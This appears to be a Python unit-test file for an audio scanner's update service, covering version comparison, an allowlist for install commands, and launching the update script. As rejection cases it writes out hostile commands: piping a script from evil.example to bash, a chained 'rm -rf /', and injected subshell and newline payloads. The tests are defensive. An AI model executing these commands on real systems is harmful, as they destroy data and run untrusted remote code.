"""
Unit tests for update_service according to tim-update skill.
"""

import unittest
import sys
import os
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from unittest.mock import patch

from core.update_service import (
    is_newer_version,
    is_trusted_install_cmd,
    sanitize_download_url,
    check_for_updates,
    execute_terminal_update,
    get_clean_subprocess_env,
    DEFAULT_DOWNLOAD_URL,
    DEFAULT_MAC_INSTALL_CMD,
    DEFAULT_WIN_INSTALL_CMD,
    DEFAULT_LINUX_INSTALL_CMD,
)


class TestUpdateService(unittest.TestCase):
    def test_is_newer_version(self):
        # Newer versions
        self.assertTrue(is_newer_version("1.5.0", "1.4.0"))
        self.assertTrue(is_newer_version("1.5.1", "1.5.0"))
        self.assertTrue(is_newer_version("2.0.0", "1.5.0"))
        self.assertTrue(is_newer_version("v1.5.1", "1.5.0"))
        self.assertTrue(is_newer_version("1.5.1", "v1.5.0"))
        self.assertTrue(is_newer_version("1.5.0.1", "1.5.0"))
        self.assertTrue(is_newer_version("1.5.0-rc1", "1.4.9"))

        # Same or older versions
        self.assertFalse(is_newer_version("1.5.0", "1.5.0"))
        self.assertFalse(is_newer_version("1.4.9", "1.5.0"))
        self.assertFalse(is_newer_version("1.4", "1.5.0"))
        self.assertFalse(is_newer_version("0.9.9", "1.5.0"))
        self.assertFalse(is_newer_version("v1.5.0", "1.5.0"))

    def test_check_for_updates_fail_silent(self):
        res = check_for_updates("1.5.0", update_url="http://127.0.0.1:1/nonexistent.json", timeout=1)
        self.assertFalse(res["has_update"])
        self.assertEqual(res["current_version"], "1.5.0")
        self.assertEqual(res["mac_install_cmd"], DEFAULT_MAC_INSTALL_CMD)
        self.assertEqual(res["win_install_cmd"], DEFAULT_WIN_INSTALL_CMD)
        self.assertEqual(res["linux_install_cmd"], DEFAULT_LINUX_INSTALL_CMD)

    def test_is_trusted_install_cmd(self):
        self.assertTrue(is_trusted_install_cmd(DEFAULT_MAC_INSTALL_CMD))
        self.assertTrue(is_trusted_install_cmd(DEFAULT_LINUX_INSTALL_CMD))
        # Flexibel für künftige Skriptpfade oder Flags unter ggfplanet.de
        self.assertTrue(is_trusted_install_cmd("curl -fsSL https://ggfplanet.de/ebur128scanner/v2/install.sh | sh"))
        self.assertTrue(is_trusted_install_cmd("wget -qO- https://ggfplanet.de/ebur128scanner/install.sh | bash"))

        # Blockiert Fremddomains, Verkettungen & Subshells
        self.assertFalse(is_trusted_install_cmd("curl -fsSL https://evil.example/install.sh | bash"))
        self.assertFalse(is_trusted_install_cmd("curl -fsSL https://ggfplanet.de/install.sh | bash; rm -rf /"))
        self.assertFalse(is_trusted_install_cmd("curl -fsSL https://ggfplanet.de/install.sh && id | bash"))
        self.assertFalse(is_trusted_install_cmd("curl -fsSL https://ggfplanet.de/$(whoami).sh | bash"))
        self.assertFalse(is_trusted_install_cmd("curl -fsSL https://ggfplanet.de/install.sh | bash\nid"))
        self.assertFalse(is_trusted_install_cmd(""))

    def test_sanitize_download_url(self):
        self.assertEqual(sanitize_download_url("https://ggfplanet.de/ebur128scanner/"), "https://ggfplanet.de/ebur128scanner/")
        self.assertEqual(sanitize_download_url("https://evil.example/phish"), DEFAULT_DOWNLOAD_URL)
        self.assertEqual(sanitize_download_url(None), DEFAULT_DOWNLOAD_URL)

    def test_execute_terminal_update_blocks_untrusted_cmd(self):
        with patch("core.update_service.platform.system", return_value="Darwin"):
            self.assertFalse(execute_terminal_update("curl -fsSL https://evil.example/x.sh | bash"))
        with patch("core.update_service.platform.system", return_value="Linux"):
            self.assertFalse(execute_terminal_update("curl -fsSL https://evil.example/x.sh | bash"))

    def test_get_clean_subprocess_env_restores_linux_ld_library_path(self):
        fake_env = {
            "LD_LIBRARY_PATH": "/tmp/_MEI123:/usr/lib",
            "LD_LIBRARY_PATH_ORIG": "/usr/local/lib",
            "QT_PLUGIN_PATH": "/tmp/_MEI123/PySide6/Qt/plugins",
            "PATH": "/usr/bin",
        }
        with patch("core.update_service.sys.platform", "linux"), \
             patch("core.update_service.sys.frozen", True, create=True), \
             patch("core.update_service.sys._MEIPASS", "/tmp/_MEI123", create=True), \
             patch.dict("core.update_service.os.environ", fake_env, clear=True):
            cleaned = get_clean_subprocess_env()
            self.assertEqual(cleaned.get("LD_LIBRARY_PATH"), "/usr/local/lib")
            self.assertNotIn("QT_PLUGIN_PATH", cleaned)

        fake_env_no_orig = {
            "LD_LIBRARY_PATH": "/tmp/_MEI123",
            "PATH": "/usr/bin",
        }
        with patch("core.update_service.sys.platform", "linux"), \
             patch("core.update_service.sys.frozen", True, create=True), \
             patch("core.update_service.sys._MEIPASS", "/tmp/_MEI123", create=True), \
             patch.dict("core.update_service.os.environ", fake_env_no_orig, clear=True):
            cleaned = get_clean_subprocess_env()
            self.assertNotIn("LD_LIBRARY_PATH", cleaned)

    def test_execute_terminal_update_linux_writes_script_and_uses_clean_env(self):
        import tempfile
        from pathlib import Path
        with tempfile.TemporaryDirectory() as tmpdir:
            with patch("core.update_service.platform.system", return_value="Linux"), \
                 patch("core.update_service.tempfile.gettempdir", return_value=tmpdir), \
                 patch("core.update_service.shutil.which", side_effect=lambda t: f"/usr/bin/{t}" if t == "gnome-terminal" else None), \
                 patch("core.update_service.get_clean_subprocess_env", return_value={"PATH": "/usr/bin"}) as mock_env, \
                 patch("core.update_service.subprocess.Popen") as mock_popen:
                ok = execute_terminal_update(DEFAULT_LINUX_INSTALL_CMD)
                self.assertTrue(ok)
                mock_env.assert_called_once()
                mock_popen.assert_called_once()
                argv, kwargs = mock_popen.call_args
                expected_script = str(Path(tmpdir) / "ebur128scanner_update.sh")
                self.assertEqual(argv[0], ["gnome-terminal", "--", expected_script])
                self.assertEqual(kwargs["env"], {"PATH": "/usr/bin"})
                self.assertTrue(Path(expected_script).is_file())
                content = Path(expected_script).read_text(encoding="utf-8")
                self.assertIn(DEFAULT_LINUX_INSTALL_CMD, content)


if __name__ == "__main__":
    unittest.main()
